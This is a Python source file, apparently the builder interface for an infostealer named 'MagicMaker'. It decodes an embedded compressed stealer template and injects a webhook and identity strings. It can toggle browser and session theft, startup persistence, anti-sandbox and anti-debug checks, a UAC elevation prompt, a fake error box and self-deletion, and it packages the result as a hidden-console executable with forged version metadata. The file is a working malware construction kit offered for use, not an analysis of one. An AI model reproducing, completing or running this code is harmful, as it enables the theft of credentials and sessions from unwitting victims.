    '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'
    'PJA6C3S8/Hh0/PJ1lRcvACMNQnBt0D3HDnzLB3cscGPXihglrobKW/D4a20EgxGMsAvoAzEoiu+j/rIF6CH8x/WcSDtOM5JU+DGd'
    'cIbl25GDigc+hw2O5QwGbxDQ3A0Dre4GYEjO6U+RMr5mFMEIZIETN2ehFwfh3HXtyJ3DaA1OFol01vvHk/eT0/Oq58FmFjQt1Ml3'
    'LQKa40VxYEc4wM5sir53ZcbQDBtoXrnQmT+8sgncljDy4QncV96r9UiJ21cmbe952U8neP0+oI0FvN4FKUUEZUfytu68043s0lp+'
    'CoJrcCEVRV2ypubPurQZpVBdfW5gCTHqnda+I7r4vw7fq0OFMCC3CJo1y+on7nLaqHf2D/eWnaBcq0e6cqtcw+I6z8erYHHJSbMO'
    'laMGX6A+8mDyI9ZG3brw9esij1k+Yl3U2euvo1v5mbNHrEFxbvTr1IEf8HhMbSJ/l37BB1CZDljdAddCSX1Wx2tkxGDlxr51zIa0'
    '1tW7Vfb6Xr6CCUSLS1OuSWqk5Io6RhQamUeNK2ZnLBikhi2XrCf1wzqNu+PMz6Epxpnqp0Yde5uScg0l0l6/6xmwduoqhU3rpvCN'
    'Zt3kp0bNehuWcs0k0l6/c+ZYM3VMfNOaKXxNzeSnRs3WMDnluuVoe33P4vLEtvmZ2k1rWL6gsFbD/FNTL8na/Y6j7PU5TMc1kjyk'
    'rwlsQ6uPRPSzptOFzNZvSPqXfX6j2p7myFktA03ucBSpZ3Iy1aQzrb29dq9J/7Kle1CULElUy23piZVThGuUSSp15ei18kh7HVW3'
    '6l8e36vF6yyl/1AULWlVC2/pnI2T6P0ZUKN+k4GcmmKho/NUb3X9sheudqYoOoByP7JkmdZui20kKAIPAS//zqPK1WWilfddONOb'
    'b79pw8NvBS4Bnq44T3h6Q5Pn5OAKHBTOOgdr3GZ+8PFV11d4TTq+v2AZSAYsEE06oH4gKSYsWdx2wJzYBy6lHQBvoyQDk9YOcHx2'
    'fG68fXe0u9MBdJ4AswaPheyAkhlmjCNZtya3xMfwUus2o03ssyj2otT4nkf8176dktAhxpHu08snZ9TGDGBnBy+PmyxRC+8FNwTM'
    'QXh7jQlWmg2y9H2+fdBRu79A7z3wSRIYL5NOkR84hOeea4c4jILI6ZLk7jdbxnmU4XILMo6rqC3b/fzY1TTXZ+29+MVXGEarqt9Y'
    'n4KuM80iGGSpvWj2C31kRaWjjYsSRuO1sbGblilUCVxqFmDKd/7nnOuPHPdcLdOIVTkMbYy1HpfDe/+rpGoFFs2BGRfQi8i1Ik/C'
    'KEgozyS9halTsPc5fGLgVekmf5B+R7Wo7ivBmyWDN0R6FT6pZH1sjmGlOqDNl8NltUDdYIX3nTfr0Dm6nNFUHD+sJL8bG2n5veY+'
    'cu0F1kafJHea67INLabuyuyeY1wt5cUM/+OTZQjKnaQG7+TcO36FM9036gN3k3UVFwnFqzf2csIi7VCa60ROWOwibUARKp+WtSyn'
    'eAAfepErCFYgdXFMf7FJ6q1/7gKNOcfsDljviJD7CdF5GFgtuEbJTRNZkeC1On3DGsu8SswNmTUJR28y28HrCxigZbqpNXm1FOZG'
    '3ObodW47eG3u+vflNcc01c5GlMgcQT4G0zpWVy3MGUdfS64HPKWbUdmi7cdrkQxuI14F+lq8Hqukc2vLNceUiesmMrlZP5VQSGvp'
    'ayOGsC+vBeYmglX5+BrMdvDajC/py6sdBRNfIE7mQEWcSHKgbOfoBY9ewNngdGvCxEvHmpSqYCKKxmR16oBP7SypBh731IECU+bT'
    'S9cwCSaV6GvYAYx/i2rb/P14LTDLj3255ln6AGcdHeARolUz0JPXCubaNraca7DC70qbdXT8Y6/Tp5VxK8fcZDCQNksFxY/7yPUT'
    'SYnFNrGvAkXg82Spa+ksKAsirmWz3vC0m2AJSmc2+/FaxlxfsjLfp8+uamarU18xMahxtmQZXVdf85SiHHk9fmVG0vXGgjwpZqEH'
    'PceCSjrNdftYKRtnb7me3NrUZ5vY1xLmmroqosIk+jr2lecXmdjlgNye9rWMaUqI3tzK7LmI3luuL94fbXI0HHWAY24wZEkdSBzd'
    'ELtq3MKTC2Wr1X/cUulh1x8R8uyya+jAX2jC6jH8PedbCnMj0Zo/cfS17MBZRkmwcm5YW7oSC5ESUyRgna1rszCHbaCbG9Ym65rj'
    'JyzKDIRK+3Sx/IQXkK5gil+HPqMiI+zqA18g3EzrGq5kmR9c3YhlxOSIivx6GoHnX3FZJFXLIpL/HlIGM42Hists95RyFXNd45BI'
    '9BrHPVgu5Uhds98pTOOIposs4hlXs972N0/I2rARfDWnLX/8GoGkYyO7jWljWUi/fqsF7Q5ReaQg1NXRLuVgVFzevJAUHxKS2iss'
    'tVewzGOHp/ZrthVNZhBcV+63Jt8ufFUIyLdYtUTKlQVOlvL4AM0ObPlfGaUWEaQVu18uvL4Wm/NQW71dg5Uq5tociSXXnA++NLtG'
    '6QjfGhfVvYldvR1XrtHnmWCFBpkcArcGRkK/Wuk37q9bdctckex5ukam5zqFPlmfKxsqVjptDfNdKztxQkWW3ikLpyDcOq1+F861'
    'iV3+7EekfhlepY55s62iMnrMjNK1i+xqHNVEN/p6uYC7r+Bb0aQrGisHRoedn3Xgkh89ZLSqyXFd8W0w5vRC1aRMXrkbVU92XLb8'
    'YAfHan+0/GGUJ2NWkHwPynwbmdXCe+6x6XioWf4GK9XvBUc1vBbGOnfUdOzwAaDBBL4tiuYwpQKbAUUlkY117I4LQiv2bj9RyyZB'
    'e0BQRoO4tEeKPwuIa448ZQGZtR+s4CRw0imAbRJDHegkDmfmqNtjBVDMOnG1M/nIHBodCszhVq1HgFDAqifi5lDAkRnLG34QwOlO'
    'xAB5Foj+16iPpKvpgrWeq8Gs2hYhZ7NFDqNGxdHaU6JJxgHsOji+R7cHvi+jfcpAvZzKZiBGowL10VnGDYEOOMBZJjKea9AabYMK'
    'W70TXWOmJZy8AL472sBOKA1TL8o21No0J9BTc0sIa2gv5u7c3UGVRGcQ/B5oK9+fiNdV0GvmcA7Et8krmp3xGI8TmiXMThsa71E2'
    '87IOhO1m4oMgjpLMOH39ZvIaK/0qIVYVoqglSq4MN4HppzW0rOhmf7g1NuB/nOGx5KOuvQWhCYbzDrXybjBY61BapHqnKlTB7Gim'
    'h3cOfQ16dZC2yj9GJ+k27Mxl0+JglLarlG7JKYV1RcssXmZTn4WNT3a0DDORu75d8RNyjfmJlpac5U94ONhUkNU4zhdmCOMYvyDq'
    '2heXnYG8rvGv4tC81PjKIFl++tz1ySzd37rZ+naL/4OJMb3J9lGcY4MmSZSk+yabheISCkw+B6zsbz+vUqy1SUk2oEcu9F3MHZSY'
    'YHR5jmFDXgL0Of3NHvx/OPntCIhD1UcbzO9Xn2BUEPvqaQJDAIvro4Pe43RoRpi/Vpv0axczP1IE7xb0dt+GMSvRNtYjNNhWk6pm'
    'YAY3zOExT9BsKXBje9BqZ2evj7hLJJvrs4kN9tnE9TQhHQ0lsuSZ2qqUSpezQE2qrd9KiYd5OzVKP9Bb4xCvwAmzKhmjgyes3fQK'
    'mcInMMzRMgZrr7RBWC8pAu5ByvbR105QwqcWSlIEwheVOQFa0mkLWqKmTWq4LCeEIGj9PoppaDw1wuKw1R80hMumSC2DtCwyijbG'
    'f3vGnRATZlJqgz4QNePQQhRd0OXk4KKyeuiR7sQ1msxmBpzWCZjuqLMt9KRywKUsG5FNqGy31fQBxoGXrLBmPLJzYnYFjromRykf'
    'ceF1yI9cSGZGjWkJB1sxLB36eNsKSRztiGT7fFpumj0cK6OXa7XAy4J9jR+mPjSmCdKnegfKVjCLa3W69arDl9MPb18fvjs6Pj/+'
    '8RwK2d5tAlVdu5wo7gkNqwT0Z8+9tml6hlmwVEUmr3gmrjeRvRi2LQhhN8y60hnJBlCiwu4bzqYkGwJax0JEjYcPod/GhZTDIeYm'
    'K8Tbb9Bs9gbOLlQK/+a2RloYW1E3wIvPbv/QqfRmzssqJbeiyB+Wy1sZHX32/RRsvd4FS1Nv6rBGMjM1cUFpFSPsJMV42U5vrHZT'
    'gViqlYWMVp57Ahv6vYG8Pg2jqcSiNj9lKaSCBgW5MPIPyqLoXdqtqp/jqms1yilb9My52qQsAnYsCDVn+EW1ue/trr+Tcc2gVByb'
    'BDLUOLHMkUHAcnod3UZnRXNZ3nFu7/GwmifXJkZtt0Xox4qeC3YbmOPXmKbB96kzVffOa9XUY1fa6G+wpQmdTb7/4fjP08MP798f'
    'vz2ffjg7fl93AMEDe/fy/NPB++PP+WXun+XixefDZZJAV/tIE1xB+/whZIKp5iZsubg37w4P3kxPDg6/f/32+BdU3qd3n755trvz'
    'NnLopmVflsPvKU/2SrOKjQzB9DQmZ2rHZYqtNUZnHy+Vgd7GW2+vz0yBq7+sNQ6AeA1NgyTvDt6iY7eXYakJCWdUifBPS5rc4jkU'
    'pOgtRhdbD9znTRcqracs4ThcBoL42GArthx01UQ8SZRXMF3sPeaOSZVZLo6PxF/S45thusAAEZbGPrnFTLAmSkc/v+vY9UazzwuR'
    '+8ViUZqGaySDa7+sRtsCQHxCnM690M3lhf+ueJbPVSKTfYlLrR/ttXabCkbMP5o96YvuWU8XCwbl6g5I3Y/Mr7cl1puUvvF7zFKa'
    'Xlltiuaa+ShTnGgb3uFBMymp0f1o73MIMxtxls5UKdiSjDo5THO4V2Ywn+tUz8uVpzmj7hlPweBZG4Or/MIy9Ko5UEIdXEMg/vSE'
    'hGRGE/1kqJj0mXWnz3j8RTi8yo/yi/Sfom/2JZbctjqX3Ir6AvP1T6rS8GnCfw3Nc5LMaFZJkq5V15IcXxKGjZxFoDvLgCaYTtrO'
    'WyNdPTEWh6uLBnzk2fH7yPKjmyk/BjPl80OdYiQCikestkwcaqFzpiC8avKAqXWgqjjlg+ZE/+IO+mIqgkbVFGDiL/mBrUli3fj5'
    'Az8JM3Es/ucm8M37ypJ6iTI48BpXshaokVdQHQpSZ4LqPloHnh/N0nXgxdz1BUmZfUYz5DWdbu/yyrReNI+NhgEtU58FDK2ViDEJ'
    'yI3YCd7f3tlqZMxOiGXxrOZbzQi9PHeiLmoGiY9arnl0y2kcOxIdq9L/sF9w2Rkzgcrbdj9UVtI/GIwZWoGhmJxdbOdxd11Jl9Ud'
    'UQ3dKwemQTdP2U90RdBNSw5KkbfR+IPxfHvH+I2xvbXzrGsBpNMHcrvTXXZ4Qgn1uf1qZLaUMR+FJo42uehrw3lrm6ET5sLgPe/p'
    'HfDaZ/Za1m39HDZ3hqNQHNqWNrG9Mdrnw70cG83WXnN5pCz71UskFdGEuK2nfAdlICUEvwupOLfPUuhvtsdC2rFYUp3MZXyAq/cO'
    'tJ97q5Y+BKo+kb2vUUMBv0oP+6ybKEqbL5xspHyPtHSSB3BWVaRdnBXjL8E0ETv54P/rXwHxKZ9mTqc8QnQ6DQgLp1NTUg/EPjI0'
    'Ur6jXPkwQXB89/8B6UIXog=='
)

# ── source helpers ────────────────────────────────────────────────────────────

def disable_feature_block(lines, method_name, label):
    result, i = [], 0
    while i < len(lines):
        line = lines[i]
        if f"StealerFunctions.{method_name}" in line:
            k = len(result) - 1
            while k >= 0 and "try:" not in result[k]:
                k -= 1
            if k >= 0:
                indent = len(result[k]) - len(result[k].lstrip())
                result = result[:k]
                i += 4
                result.append(" " * indent + f"pass  # {label} disabled")
                continue
        result.append(line)
        i += 1
    return result

def build_version_info(tool, author, ver, exe):
    vp = ver.replace("-", ".").split(".")
    while len(vp) < 4: vp.append("0")
    try: vt = tuple(int(x) for x in vp[:4])
    except: vt = (1, 0, 0, 0)
    return f"""# UTF-8
VSVersionInfo(
  ffi=FixedFileInfo(filevers={vt!r},prodvers={vt!r},
    mask=0x3f,flags=0x0,OS=0x40004,fileType=0x1,subtype=0x0,date=(0,0)),
  kids=[StringFileInfo([StringTable(u'040904B0',[
    StringStruct(u'CompanyName',u'{author}'),
    StringStruct(u'FileDescription',u'{tool}'),
    StringStruct(u'FileVersion',u'{ver}'),
    StringStruct(u'InternalName',u'{exe}'),
    StringStruct(u'LegalCopyright',u'Copyright \u00a9 {author}'),
    StringStruct(u'OriginalFilename',u'{exe}.exe'),
    StringStruct(u'ProductName',u'{tool}'),
    StringStruct(u'ProductVersion',u'{ver}')])]),
  VarFileInfo([VarStruct(u'Translation',[0x0409,1200])])]
)
"""

# ── build logic (framework-free, runs in worker thread) ───────────────────────

def _do_build(cfg: dict, log) -> bool:
    log("=" * 54)
    log("[*] Decoding embedded template...")
    source = zlib.decompress(base64.b64decode(TEMPLATE_DATA)).decode("utf-8")
    source = source.replace("\r\n", "\n")

    tool   = cfg["tool"]   or DEFAULT_TOOL
    author = cfg["author"] or DEFAULT_AUTHOR
    ver    = cfg["ver"]    or DEFAULT_VER
    exe    = cfg["exe"]    or DEFAULT_EXE
    hook   = cfg["hook"]
    outdir = cfg["outdir"] or "dist"

    log("[*] Injecting identity...")
    source = source.replace(f'"{ORIG_TOOL}"',   f'"{tool}"')
    source = source.replace(f'"{ORIG_AUTHOR}"', f'"{author}"')
    source = source.replace(f'"{ORIG_HOOK}"',   f'"{hook}"')
    source = source.replace(f'"{ORIG_VER}"',    f'"{ver}"')
    source = source.replace(ORIG_CREDIT,         f'@{author}')
    source = source.replace(f'"{ORIG_GH}"',
                             f'"https://github.com/{author}"')

    enabled_b = [k for k, _ in BROWSER_SUBS if cfg["b_subs"].get(k, True)]
    source = re.sub(r'self\.browser_infos\s*=\s*\[.*?\]',
                    f"self.browser_infos = {repr(enabled_b)}", source)

    enabled_s = [k for k, _ in SESSION_SUBS if cfg["s_subs"].get(k, True)]
    source = re.sub(r'self\.session_files\s*=\s*\[.*?\]',
                    f"self.session_files = {repr(enabled_s)}", source)

    lines = source.split("\n")
    for key, lbl, _ in FEATURE_REG:
        if not cfg["feat"].get(key, True):
            log(f"[*] Disabling: {lbl}")
            lines = disable_feature_block(lines, METHOD_MAP[key], lbl)
    source = "\n".join(lines)

    if not cfg.get("persist", True):
        source = source.replace("self.startup_persistence()",
                                "# persistence disabled")
    if not cfg.get("sandbox", True):
        source = re.sub(
            r"if Checks\.is_sandboxed\(\):[^\n]*\n[^\n]*\n[^\n]*return",
            "# anti-sandbox disabled", source)
    if not cfg.get("debug", True):
        source = re.sub(
            r"if Checks\.is_debugged\(\)[^\n]*\n[^\n]*\n[^\n]*return",
            "# anti-debug disabled", source)

    inject = []
    if cfg.get("uac"):
        inject += [
            "import ctypes as _uac_c, sys as _uac_s",
            "if not _uac_c.windll.shell32.IsUserAnAdmin():",
            "    _uac_c.windll.shell32.ShellExecuteW(",
            "        None,'runas',_uac_s.executable,' '.join(_uac_s.argv),None,1)",
            "    _uac_s.exit(0)",
        ]
    if cfg.get("mutex", True):
        inject += [
            "import ctypes as _mx",
            f'_mx_h=_mx.windll.kernel32.CreateMutexW(None,False,"{exe}_MMBMutex")',
            "if _mx.windll.kernel32.GetLastError()==183:",
            "    import sys as _mx_s;_mx_s.exit(0)",
        ]
    if cfg.get("fake_err"):
        msg   = cfg.get("fake_msg",   "").replace('"', '\\"')
        title = cfg.get("fake_title", "Error").replace('"', '\\"')
        inject += [
            "import ctypes as _fe_c",
            f'_fe_c.windll.user32.MessageBoxW(0,"{msg}","{title}",0x10)',
        ]
    if cfg.get("delay"):
        secs = cfg.get("delay_sec", 5)
        inject += ["import time as _dl_t", f"_dl_t.sleep({secs})"]

    if inject:
        block = "\n".join(inject) + "\n\n"
        source = source.replace('if __name__ == "__main__":',
                                block + 'if __name__ == "__main__":')

    if cfg.get("self_del"):
        source = source.replace(
            "    malware.main()",
            "    malware.main()\n"
            "    import subprocess as _sd_p,sys as _sd_s\n"
            "    _sd_p.Popen(['cmd','/c','timeout /t 3 & del /f /q \"'+_sd_s.executable+'\"'],\n"
            "        creationflags=0x08000000,close_fds=True)")

    tmpdir   = tempfile.mkdtemp(prefix="mmb_")
    src_path = os.path.join(tmpdir, f"{exe}.py")
    with open(src_path, "w", encoding="utf-8") as fh:
        fh.write(source)

    ver_path = os.path.join(tmpdir, "version.txt")
    with open(ver_path, "w", encoding="utf-8") as fh:
        fh.write(build_version_info(tool, author, ver, exe))

    log("[*] Running PyInstaller...")
    os.makedirs(outdir, exist_ok=True)
    cmd = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean",
        f"--name={exe}",
        f"--distpath={outdir}",
        f"--workpath={os.path.join(tmpdir,'build')}",
        f"--specpath={tmpdir}",
        f"--version-file={ver_path}",
    ]
    icon = cfg.get("icon", "")
    if icon and os.path.isfile(icon):
        cmd.append(f"--icon={icon}")
    cmd.append(src_path)
    log(f"[*] CMD: {' '.join(cmd)}\n")

    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                            text=True, encoding="utf-8", errors="replace",
                            cwd=tmpdir)
    for ln in proc.stdout:
        log(ln.rstrip())
    proc.wait()

    try: shutil.rmtree(tmpdir)
    except: pass

    out_exe = os.path.join(outdir, f"{exe}.exe")
    if proc.returncode == 0 and os.path.isfile(out_exe):
        size = os.path.getsize(out_exe) / 1_048_576
        log(f"\n[OK] {out_exe}  ({size:.1f} MB)")
        return True
    else:
        log(f"\n[FAIL] PyInstaller exit code {proc.returncode}")
        return False

# ── build worker ──────────────────────────────────────────────────────────────

class BuildWorker(QObject):
    log_sig  = Signal(str)
    done_sig = Signal(bool)

    def __init__(self, cfg):
        super().__init__()
        self.cfg = cfg

    def run(self):
        try:
            ok = _do_build(self.cfg, self.log_sig.emit)
        except Exception as exc:
            self.log_sig.emit(f"[ERR] {exc}")
            ok = False
        self.done_sig.emit(ok)

# ── UI helpers ────────────────────────────────────────────────────────────────

TRANSPARENT = "background: transparent; border: none;"

def _scroll_page(parent=None):
    """Return (scroll_area, inner_widget, inner_vbox)."""
    sa = QScrollArea(parent)
    sa.setWidgetResizable(True)
    sa.setHorizontalScrollBarPolicy(Qt.ScrollBarPolicy.ScrollBarAlwaysOff)
    sa.setStyleSheet("QScrollArea { background: transparent; border: none; }")
    inner = QWidget()
    inner.setStyleSheet(TRANSPARENT)
    sa.setWidget(inner)
    vbox = QVBoxLayout(inner)
    vbox.setAlignment(Qt.AlignmentFlag.AlignTop)
    vbox.setContentsMargins(20, 20, 20, 20)
    vbox.setSpacing(14)
    return sa, inner, vbox

def _card(parent, title: str, color: str):
    """Return (CardWidget, inner QVBoxLayout)."""
    card = CardWidget(parent)
    vbox = QVBoxLayout(card)
    vbox.setContentsMargins(18, 14, 18, 16)
    vbox.setSpacing(10)

    # header row: coloured dot + title
    hdr = QHBoxLayout()
    dot = QLabel()
    dot.setFixedSize(10, 10)
    dot.setStyleSheet(f"background: {color}; border-radius: 5px;")
    cap = CaptionLabel(title.upper())
    cap.setStyleSheet(f"color: {color}; font-weight: 600; letter-spacing: 1px;")
    hdr.addWidget(dot)
    hdr.addSpacing(6)
    hdr.addWidget(cap)
    hdr.addStretch()
    vbox.addLayout(hdr)

    sep = QFrame()
    sep.setFrameShape(QFrame.Shape.HLine)
    sep.setStyleSheet(f"color: {color}; opacity: 0.3;")
    sep.setFixedHeight(1)
    vbox.addWidget(sep)

    return card, vbox

def _field(parent_layout, label: str, default: str = "",
           placeholder: str = "", password: bool = False):
    """Add a labelled LineEdit to parent_layout. Returns the LineEdit."""
    row = QHBoxLayout()
    lbl = BodyLabel(label)
    lbl.setFixedWidth(120)
    lbl.setStyleSheet("color: #94a3b8;")
    edit = LineEdit()
    edit.setText(default)
    edit.setPlaceholderText(placeholder or label)
    edit.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Fixed)
    row.addWidget(lbl)
    row.addWidget(edit)
    parent_layout.addLayout(row)
    return edit

def _browse_field(parent_layout, label: str, default: str, is_dir=False):
    """Labelled LineEdit + Browse button. Returns the LineEdit."""
    row = QHBoxLayout()
    lbl = BodyLabel(label)
    lbl.setFixedWidth(120)
    lbl.setStyleSheet("color: #94a3b8;")
    edit = LineEdit()
    edit.setText(default)
    edit.setPlaceholderText(label)
    edit.setSizePolicy(QSizePolicy.Policy.Expanding, QSizePolicy.Policy.Fixed)
    btn = PushButton("Browse")
    btn.setFixedWidth(80)

    def _browse():
        if is_dir:
            p = QFileDialog.getExistingDirectory(None, f"Select {label}")
        else:
            p, _ = QFileDialog.getOpenFileName(
                None, f"Select {label}", "",
                "Icon files (*.ico);;All files (*.*)")
        if p:
            edit.setText(p)

    btn.clicked.connect(_browse)
    row.addWidget(lbl)
    row.addWidget(edit)
    row.addWidget(btn)
    parent_layout.addLayout(row)
    return edit

def _switch_row(parent_layout, label: str, default: bool = True,
                color: str = "#bf67ff", sub: bool = False):
    """Add a toggle row. Returns the SwitchButton."""
    row = QHBoxLayout()
    row.setContentsMargins(20 if sub else 0, 0, 0, 0)
    sw = SwitchButton()
    sw.setChecked(default)
    lbl = BodyLabel(label)
    lbl.setStyleSheet(f"color: {'#64748b' if sub else '#e2e8f0'};")
    row.addWidget(sw)
    row.addSpacing(10)
    row.addWidget(lbl)
    row.addStretch()
    parent_layout.addLayout(row)
    return sw

def _status_row(parent_layout, label: str, ok: bool):
    row = QHBoxLayout()
    dot = QLabel("●")
    dot.setStyleSheet(f"color: {'#4ade80' if ok else '#f87171'}; font-size: 10px;")
    lbl = CaptionLabel(label)
    lbl.setStyleSheet(f"color: {'#4ade80' if ok else '#f87171'};")
    row.addWidget(dot)
    row.addSpacing(4)
    row.addWidget(lbl)
    row.addStretch()
    parent_layout.addLayout(row)

# ── Tab: Identity ─────────────────────────────────────────────────────────────

class IdentityInterface(QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setObjectName("identityInterface")
        self._build()

    def _build(self):
        sa, inner, root = _scroll_page(self)
        outer = QVBoxLayout(self)
        outer.setContentsMargins(0, 0, 0, 0)
        outer.addWidget(sa)

        cols = QHBoxLayout()
        cols.setSpacing(14)
        col_l = QVBoxLayout()
        col_l.setAlignment(Qt.AlignmentFlag.AlignTop)
        col_r = QVBoxLayout()
        col_r.setAlignment(Qt.AlignmentFlag.AlignTop)
        cols.addLayout(col_l, 1)
        cols.addLayout(col_r, 1)
        root.addLayout(cols)

        # ── Tool Metadata card ────────────────────────────────────
        card, vbox = _card(inner, "Tool Metadata", "#bf67ff")
        self.e_tool   = _field(vbox, "Tool Name",   DEFAULT_TOOL,   "MagicMaker")
        self.e_author = _field(vbox, "Author",       DEFAULT_AUTHOR, "Eunyogi")
        self.e_ver    = _field(vbox, "Version",      DEFAULT_VER,    "1.0.0")
        self.e_exe    = _field(vbox, "EXE Name",     DEFAULT_EXE,    "MagicMaker")
        col_l.addWidget(card)

        # ── Delivery card ─────────────────────────────────────────
        card2, vbox2 = _card(inner, "Delivery", "#22d3ee")
